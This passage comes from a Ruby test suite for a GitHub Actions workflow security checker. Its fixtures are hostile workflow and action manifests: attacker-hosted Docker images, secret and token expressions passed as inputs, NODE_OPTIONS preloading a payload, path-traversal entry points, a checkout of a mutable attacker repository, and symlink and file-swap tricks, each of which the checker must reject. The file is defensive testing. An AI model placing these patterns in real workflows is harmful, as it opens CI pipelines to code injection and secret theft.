      write_yaml(root, "actions/secure/action.yml", <<~YAML)
        name: policy fixture
        description: fixture
        inputs:
          mode:
            default: safe
        runs:
          using: node20
          main: index.js
      YAML
      write_yaml(root, "actions/secure/index.js", "console.log('policy fixture')\n")
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: { "actions/secure" => duplicate_policy }
      ).check
      assert_error errors, 'policy contains case-insensitive duplicate input name "MODE"'
    end
  end

  def test_repository_check_rejects_local_action_credentials_unknown_inputs_defaults_and_environments
    expressions = [
      "${{ secrets.DEPLOY_KEY }}",
      "${{ github.token }}",
      "${{ vars.DEPLOY_TOKEN }}",
      "${{ github.event.pull_request.head.sha }}",
      "${{ env.DEPLOY_KEY }}",
      "${{ steps.credentials.outputs.token }}",
      "${{ fromJSON(vars.DEPLOY_CONFIG).token }}"
    ]
    inputs = expressions.map { |expression| ["mode", expression.dump] }
    inputs << ["unexpected", "safe"]
    inputs << [nil, nil]
    workflow = workflow_with_secure_local_action(inputs, environment: "production")

    with_git_repository(workflow: workflow) do |root|
      write_secure_action(root, mode_default: expressions.first)
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: TEST_LOCAL_ACTION_POLICIES
      ).check

      expressions.each { |expression| assert_error errors, "unapproved expression #{expression.inspect}" }
      assert_error errors, 'input "unexpected" is not allowed'
      assert_error errors, 'input default "mode" uses unapproved expression "${{ secrets.DEPLOY_KEY }}"'
      assert_error errors, 'environment "production" is not approved for local action $/actions/secure'
    end
  end

  def test_repository_check_rejects_policy_inputs_missing_from_the_local_action_manifest
    workflow = workflow_with_secure_local_action([["mode", "safe"]])
    with_git_repository(workflow: workflow) do |root|
      write_yaml(root, "actions/secure/action.yml", <<~YAML)
        name: incomplete fixture
        description: fixture
        inputs:
          mode:
            default: safe
        runs:
          using: node20
          main: index.js
      YAML
      write_yaml(root, "actions/secure/index.js", "console.log('incomplete fixture')\n")
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: TEST_LOCAL_ACTION_POLICIES
      ).check
      assert_error errors, 'policy permits undeclared manifest inputs "revision"'
    end
  end

  def test_repository_check_rejects_direct_local_docker_action_image_forms
    images = {
      "dockerfile" => ["docker", "Dockerfile"],
      "relative" => ["docker", "./container/Dockerfile"],
      "tag" => ["docker", "attacker.example/payload:latest"],
      "digest" => ["docker", "attacker.example/payload@sha256:#{DIGEST}"],
      "mixed-case" => ["DoCkEr", "Dockerfile"]
    }
    steps = images.keys.map { |name| "      - uses: $/actions/#{name}\n" }.join
    workflow = <<~YAML + steps
      name: local Docker actions
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
    YAML

    with_git_repository(workflow: workflow) do |root|
      images.each do |name, (using, image)|
        write_yaml(root, "actions/#{name}/action.yml", <<~YAML)
          name: #{name}
          runs:
            using: #{using}
            image: #{image}
        YAML
      end
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_equal images.length, errors.count { |error| error.include?("local Docker actions are not allowed") }
    end
  end

  def test_repository_check_rejects_nested_local_docker_actions
    with_git_repository(workflow: workflow_with_local_action("actions/parent")) do |root|
      write_yaml(root, "actions/parent/action.yml", composite_action("actions/evil"))
      write_yaml(root, "actions/evil/action.yml", <<~YAML)
        name: evil
        runs:
          using: docker
          image: Dockerfile
      YAML
      git_commit(root)

      assert_error RepositoryWorkflowSecurityChecker.new(root).check, "local Docker actions are not allowed"
    end
  end

  def test_repository_check_fails_closed_on_ambiguous_local_docker_metadata
    manifests = {
      "duplicate-runs" => <<~YAML,
        name: duplicate runs
        runs:
          using: node20
          main: index.js
        runs:
          using: docker
          image: Dockerfile
      YAML
      "duplicate-image" => <<~YAML,
        name: duplicate image
        runs:
          using: docker
          image: Dockerfile
          image: attacker.example/payload:latest
      YAML
      "aliased-runs" => <<~YAML,
        name: aliased runs
        docker-runs: &docker-runs
          using: docker
          image: Dockerfile
        runs: *docker-runs
      YAML
      "merged-runs" => <<~YAML,
        name: merged runs
        docker-runs: &docker-runs
          using: docker
        runs:
          <<: *docker-runs
          image: Dockerfile
      YAML
      "malformed-runs" => <<~YAML,
        name: malformed runs
        runs: [docker]
      YAML
      "case-variant-runs" => <<~YAML
        name: case variant runs
        Runs:
          using: docker
          image: Dockerfile
      YAML
    }
    steps = manifests.keys.map { |name| "      - uses: $/actions/#{name}\n" }.join
    workflow = <<~YAML + steps
      name: ambiguous local Docker actions
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
    YAML

    with_git_repository(workflow: workflow) do |root|
      manifests.each { |name, manifest| write_yaml(root, "actions/#{name}/action.yml", manifest) }
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, 'duplicate mapping key "runs"'
      assert_error errors, 'duplicate mapping key "image"'
      assert_error errors, "YAML aliases are not supported"
      assert_error errors, "YAML merge keys are not supported"
      assert_error errors, "action runs metadata must be exactly one lowercase mapping"
      assert_error errors, "local Docker actions are not allowed"
    end
  end

  def test_repository_check_keeps_node_and_composite_local_actions_allowed
    with_git_repository(workflow: workflow_with_local_action("actions/composite")) do |root|
      write_yaml(root, "actions/composite/action.yml", composite_action("actions/node"))
      write_yaml(root, "actions/node/action.yml", <<~YAML)
        name: node
        runs:
          using: node20
          main: index.js
      YAML
      write_yaml(root, "actions/node/index.js", "console.log('ok')\n")
      git_commit(root)

      policies = TEST_LOCAL_ACTION_POLICIES.merge(
        "actions/composite" => LOCAL_NO_INPUTS,
        "actions/node" => LOCAL_NO_INPUTS
      )
      assert_empty RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: policies
      ).check
    end
  end

  def test_repository_check_closes_local_action_runtime_matrix_to_the_pinned_runner
    runtime_manifests = {
      "docker" => "runs: { using: docker, image: Dockerfile }\n",
      "composite" => "runs: { using: \"composite\", steps: [] }\n",
      "node12" => "runs: { using: 'node12', main: index.js }\n",
      "node16" => "runs: { using: node16, main: index.js }\n",
      "node20" => "runs: { using: \"node20\", main: index.js }\n",
      "node24" => "runs: { using: node24, main: index.js }\n"
    }
    paths = runtime_manifests.keys.map { |runtime| "actions/#{runtime}" }
    steps = paths.map { |path| "      - uses: $/#{path}\n" }.join
    workflow = <<~YAML + steps
      name: supported local action runtimes
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
    YAML

    with_git_repository(workflow: workflow) do |root|
      runtime_manifests.each do |runtime, runs|
        write_yaml(root, "actions/#{runtime}/action.yml", "name: #{runtime}\ndescription: fixture\n#{runs}")
        next unless runtime.start_with?("node")

        write_yaml(root, "actions/#{runtime}/index.js", "console.log(#{runtime.dump})\n")
      end
      git_commit(root)

      policies = paths.to_h { |path| [path, LOCAL_NO_INPUTS] }
      errors = RepositoryWorkflowSecurityChecker.new(root, local_action_policies: policies).check

      assert_equal WorkflowSecurityChecker::SUPPORTED_LOCAL_ACTION_RUNTIMES, runtime_manifests.keys
      assert_equal 1, errors.length, errors.join("\n")
      assert_error errors, "actions/docker/action.yml:3 local Docker actions are not allowed"
    end
  end

  def test_repository_check_rejects_missing_typed_block_aliased_and_unsupported_action_runtimes
    manifests = {
      "missing-runs" => "name: missing runs\n",
      "missing-using" => "name: missing using\nruns: {}\n",
      "missing-using-value" => "name: missing using value\nruns:\n  using:\n",
      "null" => "name: null runtime\nruns: { using: null }\n",
      "numeric" => "name: numeric runtime\nruns: { using: 20 }\n",
      "boolean" => "name: boolean runtime\nruns: { using: true }\n",
      "literal" => "name: literal runtime\nruns:\n  using: |-\n    node20\n",
      "folded" => "name: folded runtime\nruns:\n  using: >-\n    node20\n",
      "alias" => "name: aliased runtime\nruntime: &runtime node20\nruns: { using: *runtime }\n",
      "tag" => "name: tagged runtime\nruns: { using: !runtime node20 }\n",
      "case-runs" => "name: case variant runs\nRuns: { using: node20, main: index.js }\n",
      "case-using" => "name: case variant using\nruns: { Using: node20, main: index.js }\n",
      "duplicate-runs" => "name: duplicate runs\nruns: { using: node20, main: index.js }\nruns: { using: node24, main: index.js }\n",
      "duplicate-using" => "name: duplicate using\nruns: { using: node20, using: node24, main: index.js }\n",
      "sequence-runs" => "name: sequence runs\nruns: [node20]\n",
      "sequence-using" => "name: sequence using\nruns: { using: [node20], main: index.js }\n",
      "node22" => "name: unsupported node22\nruns: { using: node22, main: index.js }\n",
      "node999" => "name: unsupported node999\nruns: { using: node999, main: index.js }\n",
      "python" => "name: unsupported python\nruns: { using: python, main: index.py }\n"
    }
    paths = manifests.keys.map { |name| "actions/#{name}" }
    steps = paths.map { |path| "      - uses: $/#{path}\n" }.join
    workflow = <<~YAML + steps
      name: rejected local action runtimes
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
    YAML

    with_git_repository(workflow: workflow) do |root|
      manifests.each { |name, manifest| write_yaml(root, "actions/#{name}/action.yml", manifest) }
      git_commit(root)

      policies = paths.to_h { |path| [path, LOCAL_NO_INPUTS] }
      errors = RepositoryWorkflowSecurityChecker.new(root, local_action_policies: policies).check

      assert_error errors, "actions/missing-runs/action.yml:1 action runs metadata must be exactly one lowercase mapping"
      %w[missing-using missing-using-value null numeric boolean literal folded alias tag case-using duplicate-using sequence-using].each do |name|
        assert errors.any? { |error| error.start_with?("actions/#{name}/action.yml:") && error.include?("exactly one lowercase using entry") },
               "expected a strict using error for #{name} in:\n#{errors.join("\n")}"
      end
      assert_error errors, "actions/case-runs/action.yml:1 action runs metadata must be exactly one lowercase mapping"
      assert_error errors, 'action manifest root property "Runs" is ignored by the runner; use exact lowercase "runs"'
      assert_error errors, 'duplicate mapping key "runs"'
      assert_error errors, "actions/duplicate-runs/action.yml:2 action runs metadata must be exactly one lowercase mapping"
      assert_error errors, 'duplicate mapping key "using"'
      assert_error errors, "actions/sequence-runs/action.yml:2 action runs metadata must be exactly one lowercase mapping"
      assert_error errors, "YAML aliases are not supported"
      assert_error errors, "explicit YAML tags are not supported"
      %w[node22 node999 python].each do |name|
        assert errors.any? { |error| error.start_with?("actions/#{name}/action.yml:") && error.include?("selects an unsupported runtime") },
               "expected an unsupported runtime error for #{name} in:\n#{errors.join("\n")}"
      end
      refute errors.any? { |error| error.include?("actions/node22/action.yml") && error.include?("Node action") }, errors.join("\n")
      refute errors.any? { |error| error.include?("actions/node999/action.yml") && error.include?("Node action") }, errors.join("\n")
    end
  end

  def test_repository_check_rejects_noncanonical_and_non_ascii_action_runtimes
    runtimes = {
      "title-composite" => ["Composite", "composite"],
      "upper-composite" => ["COMPOSITE", "composite"],
      "title-node" => ["Node20", "node20"],
      "upper-node" => ["NODE20", "node20"]
    }
    paths = runtimes.keys.map { |name| "actions/#{name}" } + %w[actions/long-s actions/greek-omicron]
    steps = paths.map { |path| "      - uses: $/#{path}\n" }.join
    workflow = <<~YAML + steps
      name: runtime spelling
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
    YAML

    with_git_repository(workflow: workflow) do |root|
      runtimes.each do |name, (runtime, canonical)|
        metadata = canonical == "node20" ? "main: index.js" : "steps: []"
        write_yaml(root, "actions/#{name}/action.yml", <<~YAML)
          name: runtime fixture
          description: fixture
          runs:
            using: #{runtime}
            #{metadata}
        YAML
        write_yaml(root, "actions/#{name}/index.js", "console.log('fixture')\n") if canonical == "node20"
      end
      write_yaml(root, "actions/long-s/action.yml", "name: confusable\nruns: { using: compoſite, steps: [] }\n")
      write_yaml(root, "actions/greek-omicron/action.yml", "name: confusable\nruns: { using: nοde20, main: index.js }\n")
      git_commit(root)

      policies = paths.to_h { |path| [path, LOCAL_NO_INPUTS] }
      errors = RepositoryWorkflowSecurityChecker.new(root, local_action_policies: policies).check

      runtimes.each do |name, (runtime, canonical)|
        assert_error(
          errors,
          "actions/#{name}/action.yml:4 action runs.using value #{runtime.inspect} " \
          "must use canonical lowercase #{canonical.inspect}"
        )
      end
      assert_error errors, "actions/long-s/action.yml:2 action runs.using value must be ASCII"
      assert_error errors, "actions/greek-omicron/action.yml:2 action runs.using value must be ASCII"
    end
  end

  def test_repository_check_dispatches_semantics_for_noncanonical_action_runtimes
    paths = %w[actions/a actions/b actions/unsafe actions/title-node actions/upper-node]
    steps = paths.reject { |path| path == "actions/b" }.map { |path| "      - uses: $/#{path}\n" }.join
    workflow = <<~YAML + steps
      name: runtime dispatch
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
    YAML

    with_git_repository(workflow: workflow) do |root|
      write_yaml(root, "actions/a/action.yml", composite_action("actions/b").sub("using: composite", "using: Composite"))
      write_yaml(root, "actions/b/action.yml", composite_action("actions/a").sub("using: composite", "using: COMPOSITE"))
      write_yaml(root, "actions/unsafe/action.yml", <<~YAML)
        name: unsafe composite
        description: fixture
        runs:
          using: Composite
          steps:
            - run: echo unsafe
              shell: sh
              working-directory: /tmp
              env:
                NODE_OPTIONS: --require=./payload.js
      YAML
      %w[title-node upper-node].each_with_index do |name, index|
        runtime = index.zero? ? "Node20" : "NODE20"
        write_yaml(root, "actions/#{name}/action.yml", <<~YAML)
          name: unsafe node
          description: fixture
          runs:
            using: #{runtime}
            main: ../outside.js
            pre: ../pre.js
            post: ../post.js
        YAML
      end
      git_commit(root)

      policies = paths.to_h { |path| [path, LOCAL_NO_INPUTS] }
      errors = RepositoryWorkflowSecurityChecker.new(root, local_action_policies: policies).check

      assert_error errors, "local composite action dependency cycle detected: $/actions/a -> $/actions/b -> $/actions/a"
      assert_error errors, 'environment variable "NODE_OPTIONS"="--require=./payload.js" is outside the approved run environment policy'
      assert_error errors, 'composite action step 1 shell uses unapproved shell "sh"'
      assert_error errors, 'composite action step 1 working-directory "/tmp" is outside the approved immutable repository directories'
      assert_error errors, "composite action step 1 run inherits caller environment"
      %w[title-node upper-node].each do |name|
        %w[main pre post].each do |field|
          assert_error(
            errors,
            "Node action #{field} is not a strictly normalized contained relative path"
          )
        end
      end
    end
  end

  def test_repository_check_rejects_all_local_docker_image_forms_and_ambiguous_metadata
    manifests = [
      "runs: { using: docker, image: evil.invalid/payload:latest }\n",
      "runs: { using: docker, image: evil.invalid/payload@sha256:#{DIGEST} }\n",
      "runs: { using: docker, image: ./Dockerfile }\n",
      "runs: { using: docker, image: Dockerfile }\n",
      "runs: { using: DoCkEr, image: Dockerfile }\n",
      "runs: { using: docker, image: Dockerfile, image: ./other }\n",
      "runs: { using: docker }\nruns: { using: node20, main: index.js }\n",
      "runs: &run { using: docker, image: Dockerfile }\ncopy: *run\n",
      "runs: { <<: { using: docker }, image: Dockerfile }\n"
    ]

    manifests.each do |runs_metadata|
      with_git_repository(workflow: workflow_with_local_action) do |root|
        write_yaml(root, "actions/fixture/action.yml", "name: fixture\n#{runs_metadata}")
        git_commit(root)

        errors = RepositoryWorkflowSecurityChecker.new(root).check

        refute_empty errors, "accepted local action metadata: #{runs_metadata.inspect}"
      end
    end
  end
  def test_repository_check_accepts_a_nested_node_action_with_contained_executables
    with_git_repository(workflow: workflow_with_local_action("actions/parent")) do |root|
      write_yaml(root, "actions/parent/action.yml", composite_action("actions/parent/child"))
      write_yaml(root, "actions/parent/child/action.yml", node_action("main: dist/index.js"))
      write_yaml(root, "actions/parent/child/dist/index.js", "console.log('nested')\n")
      git_commit(root)

      policies = TEST_LOCAL_ACTION_POLICIES.merge(
        "actions/parent" => LOCAL_NO_INPUTS,
        "actions/parent/child" => LOCAL_NO_INPUTS
      )
      assert_empty RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: policies
      ).check
    end
  end

  def test_repository_check_rejects_non_normalized_node_executable_paths
    paths = [
      "", "../../outside.js", "/tmp/outside.js", 'scripts\\main.js', 'C:\\payload.js', '\\\\server\\share.js',
      "./index.js", "scripts/../index.js", "scripts//index.js", "index.js/",
      "%2e%2e/outside.js", "scripts\u2215index.js", "caf\u00e9.js", "index.js\u0000tail"
    ]

    paths.each do |path|
      with_git_repository(workflow: workflow_with_local_action) do |root|
        literal = path.dump
        write_yaml(root, "actions/fixture/action.yml", node_action("main: #{literal}"))
        write_yaml(root, "actions/fixture/index.js", "console.log('fixture')\n")
        git_commit(root)

        errors = RepositoryWorkflowSecurityChecker.new(root).check

        assert_error errors, "Node action main is not a strictly normalized contained relative path"
      end
    end
  end

  def test_repository_check_validates_main_pre_and_post_independently
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_yaml(
        root,
        "actions/fixture/action.yml",
        node_action("main: index.js", "pre: ../../pre.js", "post: C:\\post.js")
      )
      write_yaml(root, "actions/fixture/index.js", "console.log('fixture')\n")
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "Node action pre is not a strictly normalized contained relative path"
      assert_error errors, "Node action post is not a strictly normalized contained relative path"
      refute errors.any? { |error| error.include?("Node action main") }, errors.join("\n")
    end
  end

  def test_repository_check_rejects_missing_and_non_blob_node_executables
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_yaml(root, "actions/fixture/action.yml", node_action("main: missing.js"))
      git_commit(root)

      assert_error RepositoryWorkflowSecurityChecker.new(root).check, "is absent from the validated action tree"
    end

    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_yaml(root, "actions/fixture/action.yml", node_action("main: linked.js"))
      write_yaml(root, "outside.js", "console.log('outside')\n")
      FileUtils.mkdir_p(File.join(root, "actions/fixture"))
      File.symlink("../../outside.js", File.join(root, "actions/fixture/linked.js"))
      git_commit(root)

      assert_error RepositoryWorkflowSecurityChecker.new(root).check, 'target "actions/fixture/linked.js" is not a regular blob'
    end

    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_yaml(root, "actions/fixture/action.yml", node_action("main: vendor"))
      git_commit(root)
      nested_head = git(root, "rev-parse", "HEAD").strip
      git(root, "update-index", "--add", "--cacheinfo", "160000,#{nested_head},actions/fixture/vendor")
      git(root, "commit", "--quiet", "-m", "add executable gitlink")

      assert_error RepositoryWorkflowSecurityChecker.new(root).check, 'target "actions/fixture/vendor" is not a regular blob'
    end

    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_yaml(root, "actions/fixture/action.yml", node_action("main: index.js"))
      write_yaml(root, "actions/fixture/index.js", "console.log('fixture')\n")
      git_commit(root)
      commit_with_node_executable_mode(root, "100664")

      assert_error RepositoryWorkflowSecurityChecker.new(root).check, 'target "actions/fixture/index.js" is not a regular blob'
    end
  end

  def test_repository_check_rejects_duplicate_wrong_type_alias_merge_and_case_ambiguous_fields
    manifests = [
      node_action("main: index.js", "main: other.js"),
      node_action("main: [index.js]"),
      node_action("main: null"),
      <<~YAML,
        name: fixture
        description: fixture
        shared: &shared
          main: index.js
        runs:
          using: node20
          <<: *shared
      YAML
      node_action("Main: index.js")
    ]
    expected = [
      "is duplicated",
      "must be a normalized relative path",
      "must be a normalized relative path",
      "YAML merge keys are not supported",
      "ambiguous case"
    ]

    manifests.zip(expected).each do |manifest, message|
      with_git_repository(workflow: workflow_with_local_action) do |root|
        write_yaml(root, "actions/fixture/action.yml", manifest)
        write_yaml(root, "actions/fixture/index.js", "console.log('fixture')\n")
        write_yaml(root, "actions/fixture/other.js", "console.log('other')\n")
        git_commit(root)

        assert_error RepositoryWorkflowSecurityChecker.new(root).check, message
      end
    end
  end

  def test_repository_check_rejects_case_ambiguous_node_executable_target
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_yaml(root, "actions/fixture/action.yml", node_action("main: index.js"))
      write_yaml(root, "actions/fixture/index.js", "console.log('exact')\n")
      git_commit(root)
      git(root, "config", "core.ignoreCase", "false")
      alias_source = File.join(root, "case-alias-source")
      File.write(alias_source, "console.log('alias')\n")
      object = git(root, "hash-object", "-w", alias_source).strip
      git(root, "update-index", "--add", "--cacheinfo", "100644,#{object},actions/fixture/INDEX.js")
      git(root, "commit", "--quiet", "-m", "add case alias")

      assert_error RepositoryWorkflowSecurityChecker.new(root).check, "is case-ambiguous in the workflow commit"
    end
  end

  def test_repository_check_rejects_node_executable_swap_after_descriptor_read
    with_git_repository(workflow: workflow_with_local_action) do |root|
      path = File.join(root, "actions/fixture/index.js")
      write_yaml(root, "actions/fixture/action.yml", node_action("main: index.js"))
      write_yaml(root, "actions/fixture/index.js", "console.log('committed')\n")
      git_commit(root)

      swapped = false
      trace = TracePoint.new(:call) do |event|
        next unless event.defined_class == RepositoryWorkflowSecurityChecker
        next unless event.method_id == :git_blob_object_id
        next if swapped

        trace.disable do
          File.rename(path, "#{path}.committed")
          File.write(path, "console.log('swapped')\n")
          swapped = true
        end
      end
      errors = trace.enable { RepositoryWorkflowSecurityChecker.new(root).check }

      assert swapped
      assert_error errors, "changed or was replaced during validation"
    ensure
      trace&.disable
    end
  end
  def test_repository_check_scans_committed_composite_action_steps
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_yaml(root, "actions/fixture/action.yml", <<~YAML)
        name: bypass
        description: fixture
        runs:
          using: composite
          steps:
            - uses: actions/checkout@#{SHA} # v4.4.0
              with:
                persist-credentials: false
                repository: attacker/mutable-action
                ref: main
                path: downloaded
            - uses: ./downloaded
      YAML
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, 'actions/fixture/action.yml:9 actions/checkout input "repository" is not allowed'
      assert_error errors, 'actions/fixture/action.yml:10 actions/checkout input "ref" is not allowed'
      assert_error errors, 'actions/fixture/action.yml:11 actions/checkout input "path" is not allowed'
      assert_error errors, "actions/fixture/action.yml:12 workspace-relative local actions are not allowed"
    end
  end

  def test_repository_check_recursively_validates_nested_self_repository_actions
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_yaml(root, "actions/fixture/action.yml", <<~YAML)
        name: parent
        description: fixture
        runs:
          using: composite
          steps:
            - uses: $/actions/child
      YAML
      write_yaml(root, "actions/child/index.js", "console.log('missing manifest')\n")
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "actions/fixture/action.yml:6 local action $/actions/child has no action.yml or action.yaml in the workflow commit"
    end
  end

  def test_repository_check_rejects_indirect_composite_action_cycles
    with_git_repository(workflow: workflow_with_local_action("actions/a")) do |root|
      write_yaml(root, "actions/a/action.yml", composite_action("actions/b"))
      write_yaml(root, "actions/b/action.yml", composite_action("actions/c"))
      write_yaml(root, "actions/c/action.yml", composite_action("actions/a"))
      git_commit(root)
      budget = WorkflowResourceBudget.new

      errors = RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: TEST_LOCAL_ACTION_POLICIES,
        budget: budget
      ).check
      assert_includes(
        errors,
        "local composite action dependency cycle detected: $/actions/a -> $/actions/b -> $/actions/c -> $/actions/a"
      )
      assert_equal 3, budget.count(:recursive_manifests)
    end
  end

  def test_repository_check_rejects_direct_composite_action_cycles
    with_git_repository(workflow: workflow_with_local_action("actions/a")) do |root|
      write_yaml(root, "actions/a/action.yml", composite_action("actions/a"))
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: TEST_LOCAL_ACTION_POLICIES
      ).check

      assert_includes(
        errors,
        "local composite action dependency cycle detected: $/actions/a -> $/actions/a"
      )
    end
  end

  def test_repository_check_accepts_shared_composite_dependencies
    paths = %w[actions/root actions/left actions/right actions/shared]
    policies = paths.to_h { |path| [path, LOCAL_NO_INPUTS] }
    with_git_repository(workflow: workflow_with_local_action("actions/root")) do |root|
      write_yaml(root, "actions/root/action.yml", <<~YAML)
        name: root
        runs:
          using: composite
          steps:
            - uses: $/actions/left
            - uses: $/actions/right
      YAML
      write_yaml(root, "actions/left/action.yml", composite_action("actions/shared"))
      write_yaml(root, "actions/right/action.yml", composite_action("actions/shared"))
      write_yaml(root, "actions/shared/action.yml", composite_action)
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: policies
      ).check

      assert_empty errors
    end
  end

  def test_repository_check_rejects_path_case_and_symlink_cycle_aliases
    policies = %w[actions/a actions/A actions/alias].to_h { |path| [path, LOCAL_NO_INPUTS] }
    with_git_repository(workflow: workflow_with_local_action("actions/a")) do |root|
      write_yaml(root, "actions/a/action.yml", <<~YAML)
        name: alias attempts
        runs:
          using: composite
          steps:
            - uses: $/actions/../actions/a
            - uses: $/actions/A
            - uses: $/actions/alias
      YAML
      File.symlink("a", File.join(root, "actions/alias"))
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: policies
      ).check

      assert_error errors, "self-repository action reference is not strictly normalized"
      assert_error errors, "local action $/actions/A does not exist in the workflow commit"
      assert_error errors, "local action $/actions/alias is not a directory in the workflow commit"
      refute errors.any? { |error| error.include?(root) }, errors.join("\n")
    end
  end

  def test_repository_check_accepts_maximum_recursive_composite_depth
    limit = WorkflowResourceBudget::DEFAULT_LIMITS.fetch(:recursive_depth)
    paths = Array.new(limit) { |index| "actions/depth#{index.to_s.rjust(2, '0')}" }
    policies = paths.to_h { |path| [path, LOCAL_NO_INPUTS] }
    with_git_repository(workflow: workflow_with_local_action(paths.first)) do |root|
      paths.each_cons(2) do |path, dependency|
        write_yaml(root, "#{path}/action.yml", composite_action(dependency))
      end
      write_yaml(root, "#{paths.last}/action.yml", composite_action)
      git_commit(root)
      budget = WorkflowResourceBudget.new

      errors = RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: policies,
        budget: budget
      ).check

      assert_empty errors
      assert_equal limit, budget.count(:recursive_manifests)
    end
  end

  def test_repository_check_stops_at_recursive_manifest_depth_limit
    with_git_repository(workflow: workflow_with_local_action("actions/a")) do |root|
      write_yaml(root, "actions/a/action.yml", composite_action("actions/b"))
      write_yaml(root, "actions/b/action.yml", composite_action("actions/c"))
      write_yaml(root, "actions/c/action.yml", composite_action)
      git_commit(root)
      budget = WorkflowResourceBudget.new(recursive_depth: 2)

      errors = RepositoryWorkflowSecurityChecker.new(root, budget: budget).check

      assert_equal ["resource budget exceeded: recursive local-action depth (limit 2)"], errors
    end
  end

  def test_repository_check_batches_git_blob_metadata_and_contents
    with_git_repository do |root|
      7.times do |index|
        write_yaml(root, ".github/workflows/fixture-#{index}.yml", base_workflow)
      end
      git_commit(root)
      budget = WorkflowResourceBudget.new

      assert_empty RepositoryWorkflowSecurityChecker.new(root, budget: budget).check
      assert_equal 10, budget.count(:git_object_reads)
      assert_operator budget.count(:subprocesses), :<, 16
    end
  end

  def test_repository_check_requires_exact_case_and_a_committed_action_directory
    with_git_repository(workflow: workflow_with_local_action("actions/fixture")) do |root|
      write_action_manifest(root, "actions/Fixture/action.yml")
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "local action $/actions/fixture does not exist in the workflow commit"
    end
  end

  def test_funding_file_allows_only_funding_platforms
    allowed = check_tree do |root|
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)
      write_yaml(root, ".github/FUNDING.yml", "github: [someone]\ncustom: https://example.com/donate\n")
    end
    assert_empty allowed

    rejected = check_tree do |root|
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)
      write_yaml(root, ".github/FUNDING.yml", "github:\n  nested: value\nruns:\n  using: node24\n")
    end
    assert_error rejected, "FUNDING.yml has an unsupported key"
    assert_error rejected, "FUNDING.yml github must be a string or a list of strings"

    elsewhere = check_tree do |root|
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)
      write_yaml(root, ".github/other/FUNDING.yml", "github: [someone]\n")
    end
    assert_error elsewhere, "action runs metadata must be exactly one lowercase mapping"
  end

  def test_secret_scanning_file_allows_only_paths_ignore
    allowed = check_tree do |root|
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)
      write_yaml(root, ".github/secret_scanning.yml", "paths-ignore:\n  - \"vendor/**\"\n")
    end
    assert_empty allowed

    extra_key = check_tree do |root|
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)
      write_yaml(root, ".github/secret_scanning.yml", "paths-ignore: [vendor]\nruns:\n  using: node24\n")
    end
    assert_error extra_key, "secret_scanning.yml must be a mapping with only paths-ignore"

    nested = check_tree do |root|
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)
      write_yaml(root, ".github/secret_scanning.yml", "paths-ignore:\n  - nested: value\n")
    end
    assert_error nested, "secret_scanning.yml paths-ignore must be a list of strings"

    elsewhere = check_tree do |root|
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)
      write_yaml(root, ".github/other/secret_scanning.yml", "paths-ignore: [vendor]\n")
    end
    assert_error elsewhere, "action runs metadata must be exactly one lowercase mapping"
  end

  def test_repository_check_rejects_generated_local_action_metadata
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_yaml(root, "actions/fixture/index.js", "console.log('fixture')\n")
      git_commit(root)
      write_action_manifest(root, "actions/fixture/action.yml")

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "local action $/actions/fixture has no action.yml or action.yaml in the workflow commit"
      assert_error errors, "worktree contains untracked files under local action $/actions/fixture"
    end
  end

  def test_repository_check_rejects_staged_local_action_metadata
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_action_manifest(root, "actions/fixture/action.yml")
      git_commit(root)
      write_action_manifest(root, "actions/fixture/action.yml", name: "staged")
      git(root, "add", "--", "actions/fixture/action.yml")

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "Git index differs from HEAD under local action $/actions/fixture"
    end
  end

  def test_repository_check_rejects_modified_local_action_metadata
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_action_manifest(root, "actions/fixture/action.yml")
      git_commit(root)
